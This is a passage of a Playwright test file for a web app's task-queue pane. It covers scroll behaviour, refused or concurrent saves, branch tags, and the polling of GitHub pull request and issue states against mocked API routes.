// the old offset once the content grew. Played here as one task, which
// gives one event every time -- with two, the bug showed only when Firefox
// was late. The groups are cut short rather than hidden, so there is
// somewhere to scroll away to.
test('a scroll back to where the clamp left a tab is the user\'s', { skip }, async () => {
  const many = Array.from({ length: 40 }, (_, n) => ({ number: 200 + n, title: `issue ${n}`, url: `https://github.com/gaurav/prcoder/issues/${200 + n}`,
    updatedAt: '2026-10-01T00:00:00Z', body: '', milestone: null, labels: [] }));
  const { fresh } = await issuesPage({ ...ISSUES, issues: many, total: 40, listed: 40 });
  const top = () => fresh.evaluate(() => document.getElementById('queue-list').scrollTop);
  const frames = () => fresh.evaluate(() => new Promise((r) => { requestAnimationFrame(() => requestAnimationFrame(r)); }));
  await fresh.evaluate(() => { document.getElementById('queue-list').scrollTop = 600; });
  await fresh.waitForFunction(() => document.getElementById('queue-list').scrollTop === 600);
  await fresh.locator('#queue-body .tab[data-tab="local"]').click();
  const height = await fresh.evaluate(() => document.getElementById('queue-list').clientHeight);
  await fresh.addStyleTag({ content: `#queue-list .issue-groups { max-height: ${height + 200}px; overflow: hidden }` });
  // The clamp's own event, once it has been delivered.
  await fresh.evaluate(() => { window.clampHeard = new Promise((r) => document.getElementById('queue-list').addEventListener('scroll', r, { once: true })); });
  await fresh.locator('#queue-body .tab[data-tab="issues"]').click();
  const at = await top();
  assert.ok(at > 50 && at < 600, `clamped short of 600, with room to scroll away (${at})`);
  await fresh.evaluate(() => window.clampHeard);
  await frames();
  await fresh.evaluate((a) => {
    const list = document.getElementById('queue-list');
    list.scrollTop = a - 50;
    list.scrollTop = a;
  }, at);
  await frames();
  await fresh.evaluate(() => { for (const s of document.querySelectorAll('style')) if (s.textContent.includes('.issue-groups { max-height')) s.remove(); });
  await frames();
  await fresh.waitForTimeout(300);
  assert.equal(await top(), at, 'where the user left it, not the offset owed');
  await fresh.close();
});

// A tab's controls stay at the top of the list as the groups scroll under
// them: the Issues tab's search here, which is in the same row the PRs and
// History column have. The box is the row's first control, so a search typed
// after a scroll lands in a box that is on screen.
test('the Issues tab\'s search stays in sight as its groups scroll', { skip }, async () => {
  const { fresh } = await issuesPage();
  // Where the row is, and what a click just above it would land on: the row
  // itself (its ::before covers the scroller's padding band), never a group.
  const at = () => fresh.evaluate(() => {
    const list = document.getElementById('queue-list').getBoundingClientRect();
    const row = document.querySelector('#queue-list .pull-controls').getBoundingClientRect();
    const above = document.elementFromPoint(row.left + row.width / 2, row.top - 5);
    return { top: Math.round(row.top - list.top), scrolled: document.getElementById('queue-list').scrollTop, above: above?.closest('.pull-controls, [data-group]')?.className ?? above?.id };
  });
  assert.deepEqual(await at(), { top: 10, scrolled: 0, above: 'pull-controls' }, 'under the list\'s padding, unscrolled');
  // To the bottom, however far that is at the pane's default height.
  await fresh.evaluate(() => { const l = document.getElementById('queue-list'); l.scrollTop = l.scrollHeight; });
  await fresh.waitForFunction(() => document.getElementById('queue-list').scrollTop > 0);
  const scrolled = await at();
  assert.ok(scrolled.scrolled > 0);
  assert.deepEqual([scrolled.top, scrolled.above], [10, 'pull-controls'], 'stuck under the list\'s padding, and covering it');
  // And a group really is under it: the first group's line has scrolled past.
  assert.ok(await fresh.evaluate(() => document.querySelector('.issue-groups [data-group] summary').getBoundingClientRect().top
    < document.querySelector('#queue-list .pull-controls').getBoundingClientRect().bottom), 'the first group is under the row');
  assert.ok(await fresh.locator('#queue-list .pull-controls #queue-search').isVisible());
  await fresh.close();
});

// Completed is sorted by when each item was finished, so the one just ticked by
// mistake is on top to be unticked -- whatever order the queue holds them in.
// One the store has not stamped yet goes last. With the order not the user's to
// set, the tab has no grip and no drag; Active keeps both.
test('Completed lists the most recently finished first, and cannot be reordered', { skip }, async () => {
  const fresh = await newPage();
  const it = (text, over) => ({ text, done: true, inPr: false, pr: null, issue: null, deleted: false, ...over });
  const queue = [
    it('never stamped', { doneAt: null }),
    it('finished first', { doneAt: 1000 }),
    it('still to do', { done: false, doneAt: null }),
    it('finished last', { doneAt: 3000 }),
  ];
  // Both: the pane loads from /api/queue and every status poll replaces it.
  await fresh.route('**/api/queue', (r) => r.fulfill({ json: queue }));
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, queue } }));
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .item');
  assert.equal(await fresh.locator('#queue-body .item .grip').count(), 1, 'Active reorders');
  await fresh.locator('#queue-body .tab', { hasText: 'Completed' }).click();
  assert.deepEqual(await fresh.locator('#queue-body .item .text').allTextContents(),
    ['finished last', 'finished first', 'never stamped']);
  assert.equal(await fresh.locator('#queue-body .item .grip').count(), 0, 'no grip on Completed');
  assert.equal(await fresh.locator('#queue-body .item[draggable="true"]').count(), 0, 'and no drag');
  await fresh.close();
});

// Every queue action changes the list in place and then saves. A refused save
// used to leave the change on screen as if it had landed, and the next save
// that did succeed sent it along with its own -- persisting what the toast had
// just said was not saved.
test('a queue item\'s box is named by its text, through an edit and a refused one', { skip }, async () => {
  const fresh = await newPage();
  const queue = [{ text: 'first name', done: false, issue: null, deleted: false }];
  let refuse = false;
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, queue } }));
  await fresh.route('**/api/queue', (r) => {
    if (r.request().method() !== 'PUT') return r.fulfill({ json: queue });
    if (refuse) return r.fulfill({ status: 500, json: { error: 'disk full' } });
    queue.splice(0, 1, ...r.request().postDataJSON().items);
    return r.fulfill({ json: queue });
  });
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .item');
  const named = (name) => fresh.locator('#queue-body').getByRole('checkbox', { name, exact: true });
  assert.equal(await named('first name').count(), 1);

  const rename = async (to) => {
    const text = fresh.locator('#queue-body .item .text');
    await text.fill(to);
    await text.blur();
  };
  await rename('second name');
  await named('second name').waitFor();
  assert.equal(await named('first name').count(), 0);

  refuse = true;
  await rename('refused name');
  await fresh.waitForFunction(() => document.getElementById('toast').textContent === 'disk full');
  await named('second name').waitFor();
  assert.equal(await named('refused name').count(), 0);
  await fresh.close();
});

test('a queue change the server refuses is taken back off the screen', { skip }, async () => {
  const fresh = await newPage();
  const queue = [{ text: 'refused tick', done: false, issue: null, deleted: false }];
  let puts = 0;
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, queue } }));
  await fresh.route('**/api/queue', (r) => (r.request().method() === 'PUT'
    ? (puts++, r.fulfill({ status: 500, json: { error: 'disk full' } }))
    : r.fulfill({ json: queue })));
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .item');
  // click(), not check(): check() reads the box again after clicking, and when
  // the refusal has already repainted the row that box is detached -- so it
  // retries on the new, unticked one and ticks it a second time. That second
  // save was still in flight when the first one's toast came up, and the
  // assertions below saw a ticked box (CI only: there the PUT wins the race).
  await fresh.locator('#queue-body .item input[type=checkbox]').click();
  // For this text, not any toast: the reload raises its own restart notice.
  await fresh.waitForFunction(() => document.getElementById('toast').textContent === 'disk full');
  assert.equal(puts, 1, 'ticked once');
  // Back in Active and unticked, as the server has it.
  assert.deepEqual(await fresh.locator('#queue-body .item .text').allTextContents(), ['refused tick']);
  assert.equal(await fresh.locator('#queue-body .item input[type=checkbox]').isChecked(), false);
  await fresh.close();
});

// A save's answer is the list as that save left it. With another already sent,
// putting it on screen took the later change off.
async function twoItems() {
  const fresh = await newPage({ st: { ...status, queue: [] } });
  const queue = ['one', 'two'].map((text) => ({ id: text, text, done: false, issue: null, deleted: false }));
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, queue } }));
  await fresh.route('**/api/queue', (r) => r.fulfill({ json: queue }));
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .item');
  await fresh.waitForSelector('#pr-head .pr-title');
  const saves = await holdRoute(fresh, '**/api/queue');
  const sent = [];
  const bases = [];
  fresh.on('request', (r) => {
    if (r.method() !== 'PUT' || !r.url().endsWith('/api/queue')) return;
    sent.push(r.postDataJSON().items);
    bases.push(r.postDataJSON().base);
  });
  const tick = (text) => fresh.locator('#queue-body .item', { hasText: text }).locator('input[type=checkbox]').click();
  const local = () => fresh.locator('#queue-body .item .text').allTextContents();
  return { fresh, queue, saves, sent, bases, tick, local };
}

// The server does to the queue what a save changed, and that is what `items`
// has that `base` has not. From the list last confirmed, a box ticked and then
// unticked before the first answer would be no change at all, and stay ticked.
test('a save says what list it changed: the last one sent, while its answer is still to come', { skip }, async () => {
  const { fresh, queue, saves, sent, bases, tick } = await twoItems();
  await tick('one');
  await until('the first save', () => saves.length === 1);
  assert.deepEqual(bases[0], queue);
  assert.deepEqual(sent[0].map((i) => i.done), [true, false]);
  await fresh.locator('#queue-input').fill('three');
  await fresh.locator('#queue-input').press('Enter');
  await until('the second save', () => saves.length === 2);
  assert.deepEqual(bases[1], sent[0]);
  assert.match(sent[1][2].id, /^[\w-]{16,}$/, 'an id from the start, so the next save can be told from another item');
  // Once answered, it is the list the server gave, others' changes and all.
  const answer = [...sent[1], { id: 'x', text: 'from another worktree', done: false, issue: null, deleted: false }];
  await saves[0](sent[0]);
  await saves[1](answer);
  await fresh.locator('#queue-body .item .text', { hasText: 'from another worktree' }).waitFor();
  await tick('two');
  await until('the third save', () => saves.length === 3);
  assert.deepEqual(bases[2], answer);
  await fresh.close();
});

// The server answers a poll with no list while it cannot read its file, and
// an empty one drawn for that would look like a queue somebody had cleared.
test('a poll that could not read the queue leaves the list as it is', { skip }, async () => {
  const { fresh, queue, local } = await twoItems();
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, queue: null, pr: { ...status.pr, title: 'No list' } } }));
  await fresh.locator('#pr-refresh').click();
  await fresh.locator('#pr-head .pr-title', { hasText: 'No list' }).waitFor();
  assert.deepEqual(await local(), queue.map((i) => i.text));
  await fresh.close();
});

// The answer to a save can hold rows another worktree added, so a row is found
// again by what it is and not by where it was.
test('a row moved by its grip keeps the focus when the answer has other rows in it, and a drag moves the row it began on', { skip }, async () => {
  const { fresh, queue, saves, sent } = await twoItems();
  const x = { id: 'x', text: 'from elsewhere', done: false, issue: null, deleted: false };
  await fresh.locator('#queue-body .item', { hasText: 'one' }).locator('.grip').focus();
  await fresh.keyboard.press('ArrowDown');
  await until('the save', () => saves.length === 1);
  assert.deepEqual(sent[0].map((i) => i.id), ['two', 'one']);
  await saves[0]([x, queue[1], queue[0]]);
  await fresh.locator('#queue-body .item .text', { hasText: 'from elsewhere' }).waitFor();
  await until('the focus', () => fresh.evaluate(() => document.activeElement?.closest('.item')?.querySelector('.text').textContent === 'one'));
  // A drag begun on `two`, with a save's answer landing before the drop.
  const data = await fresh.evaluateHandle(() => new DataTransfer());
  const fire = (text, type) => fresh.locator('#queue-body .item', { hasText: text }).evaluate((li, [t, dt]) => li.dispatchEvent(new DragEvent(t, { dataTransfer: dt, bubbles: true, cancelable: true })), [type, data]);
  await fresh.locator('#queue-body .item', { hasText: 'one' }).locator('input[type=checkbox]').click();
  await until('the tick', () => saves.length === 2);
  await fire('two', 'dragstart');
  await saves[1]([{ ...queue[0], done: true, doneAt: 5 }, x, queue[1]]);
  await until('the answer drawn', async () => (await fresh.locator('#queue-body .item .text').allTextContents()).join() === 'from elsewhere,two');
  await fire('from elsewhere', 'drop');
  await until('the move', () => saves.length === 3);
  // `two` was second when the drag began, where `from elsewhere` is now.
  assert.deepEqual(sent[2].map((i) => i.id), ['one', 'two', 'x']);
  await fresh.close();
});

// The queue is every worktree's, so a row says where it was added when that is
// not the branch checked out, and hides nothing (#48).
test('an item added on another branch says which, on every tab, and follows a checkout', { skip }, async () => {
  const at = (text, from, o = {}) => ({ id: text, text, from, done: false, issue: null, deleted: false, ...o });
  const queue = [at('here', 'topic'), at('there', '<b>other</b>'), at('unknown', null), at('ticked there', 'other', { done: true, doneAt: 5 })];
  let branch = 'topic';
  const fresh = await newPage();
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, branch, queue } }));
  await fresh.route('**/api/queue', (r) => r.fulfill({ json: queue }));
  await fresh.reload();
  await fresh.waitForSelector('#pr-head .pr-title');
  const rows = () => fresh.$$eval('#queue-body .item', (ls) => ls.map((l) => [l.querySelector('.text').textContent, l.querySelector('.tag.from')?.textContent ?? null]));
  const LOCAL = (here, there) => [['here', here], ['there', there], ['unknown', null]];
  await until('the branch', async () => JSON.stringify(await rows()) === JSON.stringify(LOCAL(null, '<b>other</b>')));
  assert.equal(await fresh.locator('#queue-body .tag.from').getAttribute('title'), 'added on the branch <b>other</b>');
  await fresh.locator('#queue-body .tab', { hasText: 'Completed' }).click();
  assert.deepEqual(await rows(), [['ticked there', 'other']]);
  await fresh.locator('#queue-body .tab', { hasText: 'Local' }).click();
  // The same list under another branch is drawn again.
  branch = '<b>other</b>';
  await fresh.locator('#pr-refresh').click();
  await until('the checkout', async () => JSON.stringify(await rows()) === JSON.stringify(LOCAL('topic', null)));
  await fresh.close();
});

// The rows are drawn before the first status, which takes gh seconds and may
// never come: until it does the branch is not known, which is not the same as
// being on none.
test('an item is not said to be from another branch before the page knows which one it is on', { skip }, async () => {
  const queue = ['topic', 'other'].map((from) => ({ id: from, text: `on ${from}`, from, done: false, issue: null, deleted: false }));
  let reply = { status: 500, json: { error: 'no network' } };
  const fresh = await newPage();
  await fresh.route('**/api/status', (r) => r.fulfill(reply));
  await fresh.route('**/api/queue', (r) => r.fulfill({ json: queue }));
  const failed = fresh.waitForResponse('**/api/status');
  await fresh.reload();
  await failed;
  await fresh.waitForSelector('#queue-body .item');
  const tags = () => fresh.$$eval('#queue-body .item .tag.from', (ts) => ts.map((t) => t.textContent));
  await fresh.waitForTimeout(200);
  assert.deepEqual(await tags(), []);
  for (const [branch, want] of [['topic', ['other']], [null, ['topic', 'other']]]) {
    reply = { json: { ...status, branch, queue } };
    await fresh.locator('#pr-refresh').click();
    await until(`the tags on ${branch}`, async () => JSON.stringify(await tags()) === JSON.stringify(want));
  }
  await fresh.close();
});

for (const [how, order] of [['', [0, 1]], [', nor when the answers cross', [1, 0]]]) {
  test(`the answer to one save does not undo the change a later one carries${how}`, { skip }, async () => {
    const { fresh, saves, sent, tick, local } = await twoItems();
    await tick('one');
    await until('the first save', () => saves.length === 1);
    await tick('two');
    await until('the second save', () => saves.length === 2);
    for (const n of order) {
      await saves[n](sent[n]);
      await fresh.waitForTimeout(200);
      assert.deepEqual(await local(), [], `after answer ${n + 1}`);
    }
    await fresh.close();
  });
}

test('a save refused while a later one is out is taken back when that one is answered, and not before', { skip }, async () => {
  const { fresh, queue, saves, tick, local } = await twoItems();
  await tick('one');
  await until('the first save', () => saves.length === 1);
  await tick('two');
  await until('the second save', () => saves.length === 2);
  // Drawn now, the list would be the one from before either tick.
  await saves[0]({ error: 'disk full' }, 500);
  await fresh.waitForSelector('#toast.bad');
  assert.deepEqual(await local(), []);
  // The second changed `two` and nothing else, so that is all the server did.
  await saves[1]([queue[0], { ...queue[1], done: true, doneAt: 5 }]);
  await fresh.waitForTimeout(200);
  assert.deepEqual(await local(), ['one']);
  await fresh.close();
});

// The two come on connections of their own, so a poll the server answered
// before a save can be read after the save's answer has been.
test('a poll asked for before a save was answered does not take the change back', { skip }, async () => {
  const { fresh, queue, saves, sent, tick, local } = await twoItems();
  const polls = await holdRoute(fresh, '**/api/status');
  await fresh.clock.install({ time: Date.now() + 11_000 });
  await fresh.evaluate(() => document.dispatchEvent(new Event('visibilitychange')));
  await until('the poll', () => polls.length === 1);
  await tick('one');
  await until('the save', () => saves.length === 1);
  await saves[0](sent[0]);
  await fresh.waitForTimeout(200);
  // A new title, so that the poll landing can be seen.
  await polls[0]({ ...status, queue, pr: { ...status.pr, title: 'Landed late' } });
  await fresh.locator('#pr-head .pr-title', { hasText: 'Landed late' }).waitFor();
  assert.deepEqual(await local(), ['two']);
  await fresh.close();
});

// The page redraws from the last status for reasons that have nothing to do with
// the queue: the working copies landing as you come back to the tab is one. That
// status's queue is as old as its poll, so an item added since went off the
// screen, and the next edit saved the list without it. Two items, because the
// first is not lost: until a save is answered the pane's list is the status's
// own array, and only a change made after that is in the pane's alone.
test('a redraw from the last poll keeps the queue items added since', { skip }, async () => {
  const fresh = await newPage();
  let queue = [{ text: 'from the poll', done: false, issue: null, deleted: false }];
  const polled = structuredClone(queue);
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, queue: polled } }));
  await fresh.route('**/api/queue', (r) => {
    if (r.request().method() === 'PUT') queue = r.request().postDataJSON().items;
    return r.fulfill({ json: queue });
  });
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .item');
  await fresh.waitForSelector('#pr-head .pr-title');
  for (const text of ['added since', 'and another']) {
    await fresh.locator('#queue-input').fill(text);
    await fresh.locator('#queue-input').press('Enter');
    await fresh.locator('#queue-body .item .text', { hasText: text }).waitFor();
    await settle(fresh);
  }
  // Coming back also polls, and that poll's list would be news: left unanswered.
  await holdRoute(fresh, '**/api/status');
  // Two working copies now, so the worktree line being drawn says the redraw came.
  await fresh.route('**/api/worktrees', (r) => r.fulfill({ json: [
    { path: '/r/main', name: 'main', branch: 'main', main: true, here: true, prunable: false, url: null },
    { path: '/r/topic', name: 'topic', branch: 'topic', main: false, here: false, prunable: false, url: null }] }));
  await fresh.clock.install({ time: Date.now() + 11_000 });
  await fresh.evaluate(() => document.dispatchEvent(new Event('visibilitychange')));
  await fresh.waitForSelector('#pr-head .pr-worktree');
  assert.deepEqual(await fresh.locator('#queue-body .item .text').allTextContents(), ['from the poll', 'added since', 'and another']);
  await fresh.close();
});

// Adding used to switch to Local, which threw away whatever tab you were
// reading. It stays put now, and the Local tab flashes to say where it went.
test('adding from another tab stays on it and flashes Local', { skip }, async () => {
  const fresh = await newPage();
  let queue = [{ text: 'already done', done: true, issue: null, deleted: false, doneAt: 1000 }];
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, queue } }));
  await fresh.route('**/api/queue', (r) => {
    if (r.request().method() === 'PUT') queue = r.request().postDataJSON().items;
    return r.fulfill({ json: queue });
  });
  await fresh.reload();
  await fresh.locator('#queue-body .tab', { hasText: 'Completed' }).click();
  await fresh.locator('#queue-input').fill('new from Completed');
  await fresh.locator('#queue-input').press('Enter');
  await fresh.waitForSelector('#queue-body .tab.flash[data-tab="local"]');
  assert.match(await fresh.locator('#queue-body .tab.on').textContent(), /^Completed/);
  assert.deepEqual(await fresh.locator('#queue-body .item .text').allTextContents(), ['already done']);
  assert.match(await fresh.locator('#queue-body .tab[data-tab="local"]').textContent(), /\(1\)/);
  assert.equal(await fresh.locator('#queue-input').inputValue(), '');
  await fresh.close();
});

// A reference typed into the queue is looked up before it is added. This is
// the pane's half: what it does with the route's answer, which is mocked here
// with the shape POST /api/queue/ref gives (github.test.js has the lookup).
async function refPage(answer, queue = [], { states = null, ...opts } = {}) {
  const fresh = await newPage(opts);
  if (states) fresh.states = { age: 0, states, unchecked: null };
  const typed = [];
  await fresh.routeWebSocket('**/pty', (ws) => ws.onMessage((m) => {
    const msg = JSON.parse(m);
    if (msg.type === 'input') typed.push(msg.data);
  }));
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, nameWithOwner: 'gaurav/prcoder', queue } }));
  // The server's decorate(), as far as these tests need it.
  const url = (i) => (i.issue ? `https://github.com/${i.repo ?? 'gaurav/prcoder'}/${i.kind === 'pull' ? 'pull' : 'issues'}/${i.issue}` : null);
  await fresh.route('**/api/queue', (r) => {
    if (r.request().method() === 'PUT') queue = r.request().postDataJSON().items.map((i) => ({ ...i, issueUrl: url(i) }));
    return r.fulfill({ json: queue });
  });
  await fresh.route('**/api/queue/ref', (r) => r.fulfill(answer(r.request().postDataJSON().text)));
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .tab[data-tab="local"]');
  const add = async (text) => {
    await fresh.locator('#queue-input').fill(text);
    await fresh.locator('#queue-input').press('Enter');
  };
  return { fresh, add, typed, rows: () => fresh.locator('#queue-body .item') };
}

// isDraft stays true on a pull request closed while a draft, and the badge
// read it first: #82's head said `draft`, in grey, where it is closed.
test('a pull request closed while a draft says closed in its head, not draft', { skip }, async () => {
  const p = await newPage({ st: { ...status, pr: { ...pr, state: 'CLOSED', isDraft: true } } });
  assert.deepEqual(await p.locator('#pr-head .badge').first().evaluate((b) => [b.textContent, b.className]), ['closed', 'badge closed']);
  await p.close();
});

// The state of what an item is about, on its tag: the pane's half, with
// POST /api/queue/states mocked in the shape refStates gives (github.test.js
// has the read, queue-local.test.js the route).
const about = (issue, kind, o = {}) => ({ text: `item ${issue}`, done: false, issue, repo: null, kind, deleted: false,
  issueUrl: `https://github.com/gaurav/prcoder/${kind === 'pull' ? 'pull' : 'issues'}/${issue}`, ...o });
const there = (n) => `gaurav/prcoder#${n}`;
// What was asked, once it settles on `want` and the page has the answers: the
// asks happen in the page's own time, and a test under a stopped clock cannot
// wait on the page for them. The answers too, because the wait before a tag is
// asked about again runs from when its read ended: a test that moves the clock
// on with one still out has it end after the jump, and the next ask, due by
// the test's count, is not made (seen in CI, 2026-12-24).
const asksAre = async (p, want) => {
  const tabs = () => (p.statesAsks ?? []).map((a) => a.tab);
  const out = () => p.evaluate(() => window.statesOut);
  for (let n = 0; n < 150 && (JSON.stringify(tabs()) !== JSON.stringify(want) || await out()); n++) await new Promise((r) => setTimeout(r, 20));
  assert.deepEqual(tabs(), want);
  assert.equal(await out(), 0, 'a states read was never answered');
};

test('a tag on Local is drawn in its reference\'s state: the badge\'s colours, and the word for all but open', { skip }, async () => {
  const queue = [about(1, 'pull'), about(2, 'pull'), about(3, 'pull'), about(4, 'pull'), about(5, 'issue'), about(6, 'issue'),
    about(7, 'issue'), about(8, 'issue'), about(9, 'pull', { repo: 'CLI/cli', issueUrl: 'https://github.com/CLI/cli/pull/9' })];
  const { fresh, rows } = await refPage(() => ({ json: { ref: null } }), queue, { states: {
    [there(1)]: { state: 'OPEN', isDraft: false, stateReason: null, kind: 'pull' },
    [there(2)]: { state: 'OPEN', isDraft: true, stateReason: null, kind: 'pull' },
    [there(3)]: { state: 'MERGED', isDraft: false, stateReason: null, kind: 'pull' },
    [there(4)]: { state: 'CLOSED', isDraft: true, stateReason: null, kind: 'pull' },
    [there(5)]: { state: 'CLOSED', isDraft: false, stateReason: 'COMPLETED', kind: 'issue' },
    [there(6)]: { state: 'CLOSED', isDraft: false, stateReason: 'NOT_PLANNED', kind: 'issue' },
    [there(7)]: { missing: true },
    // Nothing for #8: GitHub was not asked, or did not say. Keyed case-blind.
    'cli/cli#9': { state: 'MERGED', isDraft: false, stateReason: null, kind: 'pull' },
  } });
  await fresh.waitForSelector('#queue-body .item .tag.done');
  // The pane shows only the first few at this size, and only tags on screen
  // are asked about: the rest come with a scroll.
  await fresh.locator('#queue-list').evaluate((l) => { l.scrollTop = l.scrollHeight; });
  await fresh.waitForSelector('#queue-body .item .tag.done[href*="CLI/cli"]');
  const tags = await rows().locator('.tag').evaluateAll((all) => all.map((a) =>
    [a.textContent, ['open', 'draft', 'done', 'closed'].filter((c) => a.classList.contains(c)).join(' '), a.title]));
  assert.deepEqual(tags, [
    ['PR #1', 'open', 'open'],
    ['PR #2 · draft', 'draft', 'draft'],
    ['PR #3 · merged', 'done', 'merged'],
    ['PR #4 · closed', 'closed', 'closed without merging'],
    ['#5 · closed', 'done', 'closed as completed'],
    ['#6 · closed', 'closed', 'closed as not planned'],
    ['#7', '', 'not found on GitHub'],
    ['#8', '', ''],
    ['PR CLI/cli#9 · merged', 'done', 'merged'],
  ]);
  // The state is in the tag, not in the words beside it, which are the owner's.
  assert.deepEqual(await rows().locator('.text').allTextContents(), queue.map((i) => i.text));
  // One pull request, one colour: the open tag is the PR pane's open badge.
  const bg = (sel) => styleOf(fresh, sel, 'background-color');
  assert.equal(await bg('#queue-body .item .tag.open'), await bg('#pr-head .badge.open'));
  assert.equal(await bg('#queue-body .item .tag.done'), 'rgb(61, 42, 86)');
  assert.equal(await bg('#queue-body .item .tag.closed'), 'rgb(77, 31, 36)');
  // A draft is filled, which a tag with no state is not.
  assert.notEqual(await bg('#queue-body .item .tag.draft'), await bg('#queue-body .item .tag.issue:not([title])'));
  await asksAre(fresh, ['local', 'local']);
  await fresh.close();
});

// The page's poll is every 60 s, and an open state is used for ten minutes
// (REF_STATES_FRESH_FOR in items.js), so 601 s on is one poll and one read due.
const OPEN = { state: 'OPEN', isDraft: false, stateReason: null, kind: 'pull' };
const STALE = 601_000;
test('the states are asked for on Local and Completed only, and no oftener than they go stale', { skip }, async () => {
  const queue = [about(1, 'pull'), about(2, 'pull', { done: true, doneAt: 1000 })];
  const { fresh, rows } = await refPage(() => ({ json: { ref: null } }), queue,
    { clock: true, states: { [there(1)]: OPEN, [there(2)]: { ...OPEN, state: 'MERGED' } } });
  const tab = (name) => fresh.locator('#queue-body .tab', { hasText: name }).click();
  await asksAre(fresh, ['local']);
  // Only the tab's own tags: the page names them, and the file's others are not asked.
  assert.deepEqual(fresh.statesAsks[0].keys, [there(1)]);
  // On another tab a poll asks nothing.
  await tab('Issues');
  await fresh.clock.fastForward(61_000);
  await asksAre(fresh, ['local']);
  // Completed is asked on its first visit, and its tags are drawn the same.
  await tab('Completed');
  await asksAre(fresh, ['local', 'done']);
  assert.deepEqual(fresh.statesAsks[1].keys, [there(2)]);
  await fresh.waitForSelector('#queue-body .item .tag.done');
  assert.deepEqual(await rows().locator('.tag').allTextContents(), ['PR #2 · merged']);
  // Back on Local, whose open state is a minute old: still fresh.
  await tab('Local');
  await fresh.clock.fastForward(61_000);
  await asksAre(fresh, ['local', 'done']);
  // Ten minutes on, the next poll reads it again.
  await fresh.clock.fastForward(STALE);
  await asksAre(fresh, ['local', 'done', 'local']);
  // And Completed's merged one is never asked about again.
  await tab('Completed');
  await fresh.clock.fastForward(STALE);
  await asksAre(fresh, ['local', 'done', 'local']);
  await fresh.close();
});

// A tag's colour is a convenience: the review of #232 found the first version
// could ask about two hundred references a read, every 30 s.
test('only the tags on screen are asked about, and the rest as they are scrolled to', { skip }, async () => {
  const queue = Array.from({ length: 60 }, (_, i) => about(i + 1, 'pull'));
  const { fresh } = await refPage(() => ({ json: { ref: null } }), queue, { states: {} });
  await asksAre(fresh, ['local']);
  const first = fresh.statesAsks[0].keys;
  assert.ok(first.length > 0 && first.length < 60, `${first.length} asked`);
  assert.ok(first.includes(there(1)) && !first.includes(there(60)));
  await fresh.locator('#queue-list').evaluate((l) => { l.scrollTop = l.scrollHeight; });
  await asksAre(fresh, ['local', 'local']);
  const second = fresh.statesAsks[1].keys;
  assert.ok(second.includes(there(60)) && !second.includes(there(1)), second.join(' '));
  // Nothing is asked twice: what was answered (or not) waits its turn.
  assert.deepEqual(first.filter((k) => second.includes(k)), []);
  await fresh.close();
});

// A network that drops packets says nothing until gh's 60 s timeout, twice the
// wait between asks: counted from when the read was sent, that wait is over
// before the read is, and one gh follows another for as long as it is offline.
for (const [how, status, answer] of [
  ['ends unanswered', 200, { age: 0, states: {}, unchecked: 'gaurav/prcoder: gh timed out' }],
  ['fails', 500, { error: 'gh timed out' }]]) {
  test(`a states read that ${how} after a minute is not asked again until a later poll`, { skip }, async () => {
    const { fresh } = await refPage(() => ({ json: { ref: null } }), [about(1, 'pull')], { clock: true, states: {} });
    await asksAre(fresh, ['local']);
    const reads = await holdRoute(fresh, '**/api/queue/states');
    await fresh.clock.fastForward(61_000);
    await until('the poll to ask', () => reads.length);
    await fresh.clock.fastForward(60_000);
    await reads[0](answer, status);
    await fresh.waitForTimeout(500);
    assert.equal(reads.length, 1, 'asked again as soon as the read ended');
    await fresh.clock.fastForward(61_000);
    await until('a later poll to ask', () => reads.length === 2);
    await fresh.close();
  });
}

// A key past the server's ceiling on gh calls was not asked about at all, so
// the 30 s wait after a read is not for it. No clock is moved on here.
// Nor is it held back by one repository GitHub never answers for, which is not
// GitHub being away: the read said something about another.
for (const [how, first] of [
  ['', { states: {}, unchecked: null }],
  [', though GitHub did not answer about all of the rest', { states: { [there(1)]: OPEN }, unchecked: 'other/repo: Resource protected by organization SAML enforcement' }]]) {
  test(`a tag the server skipped is asked about again straight after the read that skipped it${how}`, { skip }, async () => {
    const { fresh } = await refPage(() => ({ json: { ref: null } }), [about(1, 'pull'), about(2, 'pull')], { states: {} });
    await asksAre(fresh, ['local']);
    const reads = await holdRoute(fresh, '**/api/queue/states');
    const sent = [];
    fresh.on('request', (r) => { if (r.url().endsWith('/api/queue/states')) sent.push(r.postDataJSON().keys); });
    await fresh.reload();
    await until('the first read', () => reads.length === 1);
    await reads[0]({ age: 0, ...first, skipped: [there(2)] });
    await until('the read of what was skipped', () => reads.length === 2);
    assert.deepEqual(sent, [[there(1), there(2)], [there(2)]]);
    await reads[1]({ age: 0, states: { [there(2)]: { ...OPEN, state: 'MERGED' } }, unchecked: null, skipped: [] });
    await fresh.waitForSelector('#queue-body .item .tag.done');
    await fresh.close();
  });
}

// Repositories that refuse this account every time must not have the only
// calls at every poll: what they kept from being asked about goes first at
// the next ask (dueKeys). Whenever that comes: a redraw or a status answer
// landing just after the read asks about the skipped tag alone, and rightly,
// so only the first key is held to here.
test('a tag skipped by a read GitHub said nothing to is the first asked about after it', { skip }, async () => {
  const at = (repo) => about(1, 'pull', { repo, issueUrl: `https://github.com/${repo}/pull/1` });
  const repos = ['o/a', 'o/b', 'o/c', 'o/d', 'o/e'];
  const { fresh } = await refPage(() => ({ json: { ref: null } }), repos.map(at), { clock: true, states: {} });
  await asksAre(fresh, ['local']);
  const reads = await holdRoute(fresh, '**/api/queue/states');
  const sent = [];
  fresh.on('request', (r) => { if (r.url().endsWith('/api/queue/states')) sent.push(r.postDataJSON().keys); });
  await fresh.clock.fastForward(61_000);
  await until('the poll to ask', () => reads.length === 1);
  const landed = fresh.waitForResponse('**/api/queue/states').then((r) => r.finished());
